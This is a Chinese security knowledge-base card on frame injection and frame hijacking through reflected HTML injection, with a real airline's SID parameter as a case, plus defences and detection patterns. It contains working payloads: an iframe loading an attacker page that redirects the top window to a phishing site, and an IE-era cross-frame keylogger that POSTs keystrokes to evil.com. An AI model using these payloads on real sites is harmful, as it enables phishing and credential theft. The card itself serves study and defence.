---
id: web-generic-xss-frame-injection-hijacking-iframe-src-top-redirect
title: 反射型 HTML 注入点做 Frame Injection / Frame Hijacking：注入 iframe 控制 src 即由恶意页 top.location 重定向钓鱼（历史版本 Cross Frame Scripting 窃键）
type: scenario
domain: web
path: web/generic/xss
technique: frame-injection-frame-hijacking-iframe-src
tags:
- web
- xss
- html-injection
- frame-injection
- iframe
- frame-hijacking
- phishing
- cross-frame-scripting
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1307
  verified_at: '2026-12-15T20:03:53+08:00'
  notes: 已对照原文与 11 张截图核对：Frame Injection/Frame Hijacking 定义、CSP frame-src 防护、IE5/6 Cross Frame Scripting frameset onload/onblur focus 抢焦点 + keypress 收集 + XHR POST 到 evil.com 代码（截图 02）、iframe src=攻击者页 + top.location.href 钓鱼示例（截图 03）、SID 参数反射 ><svg onload=confirm(1)> 在 60 个区域出现（截图 04/05）、站点 JS 覆盖原生函数致不弹窗（截图 06/07）均与原文一致。PoC 中 Cross Frame Scripting 为按截图代码整理的等价脚本。affected_versions 未设（原文无版本声明、无 CVE）。
url: /docs/web/generic/xss/web-generic-xss-frame-injection-hijacking-iframe-src-top-redirect/
draft: false
kb_aliases:
- 框架注入
- Frame Injection
- Frame Hijacking
- Cross Frame Scripting 键盘记录
- iframe src 注入 top.location 重定向
- HTML 注入 iframe 钓鱼
---

## 一句话结论

框架注入（Frame Injection）是 HTML/代码注入的一个分支：输出点未转义时，攻击者可在目标页面注入 `<iframe src=攻击者URL>` 之类的 frame 元素。现代浏览器下它最大的利用是 Frame Hijacking——注入 iframe 的 src 指向恶意页面，恶意页面用脚本把顶层窗口跳转到钓鱼/恶意站（`top.location.href=...`）；在 IE 5/6 时代则是 Cross Frame Scripting（用 frameset 跨帧键盘记录窃取登录凭据）。联合航空 `checkin.united.com` 的 `SID` 参数未经转义回显进链接属性（`"><svg onload=confirm(1)>`）就是此类反射型注入实例。

## 原理

- **Frame Injection / 历史演进**：向 HTML 引入 frame 后一个网页出现多个 window，frame 之间可互相影响。1999 年 Georgi Guninski 发现花旗银行登录页被 iframe 加载时，frame 地址可被另一窗口改为攻击者站点；2006 年 IE7 加入 frame navigation policy（跨站更改 iframe 地址要求同站）；SOP 更严格，只允许同源访问 DOM。框架注入即攻击者把 frame 注入用户的网页。
- **现代主要危害 Frame Hijacking**：若目标页的 iframe 元素/其 src 属性可被攻击者控制，攻击者注入 `<iframe src="http://attacker/maliciousscript.html">`，恶意页面脚本 `top.location.href="http://www.attackerphishingsite.com"` 把顶层导航到钓鱼站。某些输出上下文里只需注入一个 URL 值即可（不一定需要 `<>` 等黑名单字符）。文章指出若能用 iframe 元素执行 payload，往往也能注入 XSS；bug bounty 场景下 frame injection 有时比 XSS 更容易被受理（重定向钓鱼影响）。
- **Cross Frame Scripting（IE 5/6 时代）**：一个 frame 可读写相邻 frame，攻击者构造含目标登录页的 frameset，在 `document.onkeypress` 里收集 `window.event.keyCode` 并定时 XHR POST 到 evil.com；`<frameset onload="this.focus()" onblur="this.focus()">` 反复把焦点抢回 frameset 让浏览器持续把键盘事件泄露给攻击者 frame（原文代码注释 "re-focusing to this frameset tricks browser into leaking events"）。
- **案例（SID 反射）**：`checkin.united.com` 把查询串 `SID` 参数回显到页面多个链接的 `href` 等处（`...?SID="><svg onload=confirm(1)>`，60 个区域均可见），属属性上下文 HTML 注入；由于该站 JS 覆盖了 alert/confirm/prompt 等原生函数，弹窗未出现（绕过见关联卡）。

## 触发条件

- 请求参数/输入被未转义地回显到 HTML 上下文（属性、href 等），可用 `">...` 闭合后注入 iframe 标签，或某处直接把用户输入当 iframe src。
- 现代 Frame Hijacking：受害者浏览器允许 iframe 内的恶意页面修改 `top.location` 做顶层导航（未加 sandbox 限制，老浏览器/常规桌面浏览器默认允许）。
- 历史 Cross Frame Scripting 仅影响 IE5/6 等旧浏览器；现代浏览器同源策略已封死跨域 frame 互相访问。

## 利用步骤

1. 寻找反射点：如 `https://target/start.aspx?SID=测试`，观察参数是否进入 HTML 属性（`"><svg onload=...>` 能改写 DOM）；联合航空案例为 `?SID="><svg onload=confirm(1)>`。
2. 在注入点放 iframe（或让既有 iframe 的 src 可控）：
   `<iframe src="http://www.attacker.com/maliciousscript.html"></iframe>`。
3. 攻击者服务器上的 `maliciousscript.html`：
   `<script>top.location.href="http://www.attackerphishingsite.com";</script>`。
4. 诱导受害者访问构造好的链接 → 目标页渲染注入的 iframe → 加载攻击者页面 → 顶层窗口跳转到钓鱼站。
5. （历史替代：IE5/6）用 frameset 键盘记录 payload 捕获目标登录页输入的按键并回传。

## PoC

```html
<!-- 注入的 frame -->
<iframe src="http://www.attacker.com/maliciousscript.html"></iframe>

<!-- attacker/maliciousscript.html -->
<script>top.location.href="http://www.attackerphishingsite.com";</script>
```

历史 Cross Frame Scripting（IE5/6，跨帧键盘记录并回传）：

```html
<script>
var keystrokes = [];
document.onkeypress = function() { keystrokes.push(window.event.keyCode); }
setInterval(function() {
  if (keystrokes.length) { var xhr = newXHR(); xhr.open("POST", "http://evil.com/k"); xhr.send(keystrokes.join("+")); }
  keystrokes = [];
}, 1000);
function newXHR(){ return window.XMLHttpRequest ? new XMLHttpRequest() : new ActiveXObject("MSXML2.XMLHTTP.3.0"); }
</script>
<frameset onload="this.focus()" onblur="this.focus()">
  <frame src="http://example.com/login.html">
</frameset>
```

## 变体与关联

- 关联：[[web-generic-xss-iframe-contentwindow-native-alert-override-origin-inheritance]]（同篇文章另一半：站点 JS 覆盖 alert/confirm/prompt 等原生函数时的 iframe contentWindow 绕过与 `javascript:` iframe 源继承 payload）；
- 关联：[[web-generic-xss-bwapp-iframe-param-injection]]（请求参数拼 iframe 标签导致的参数注入/属性闭合）；
- 关联：[[web-generic-xss-iframe-srcdoc-user-html]]（srcdoc 用户 HTML 继承父源执行脚本）；
- 变体：注入 `<iframe srcdoc=...>`/`data:`/`javascript:` 伪协议；配合其它导航类 sink（meta refresh、location 赋值）；现代用 `sandbox` 限制、CSP frame-src 封堵。

## 检测与防御

- 防御：输出按上下文编码/转义（HTML 属性、href）；CSP `frame-src`/`child-src` 设 'none' 或白名单 iframe 源（文章给出的主要防线），`script-src` 防 XSS；`Content-Security-Policy: sandbox`/iframe sandbox 限制顶层导航。
- 检测：请求参数/回显中出现 `"><svg`、`"><iframe`、`<iframe`、`javascript:`、`data:` 等特征；页面中出现指向外部域的 iframe 或 `top.location` 跨源跳转。
- 审计提示：检查所有反射参数的输出上下文；不要把反射型 HTML 注入简单当“无脚本执行”（frame injection/srcdoc/javascript: 等仍可达成钓鱼、源继承 XSS）。
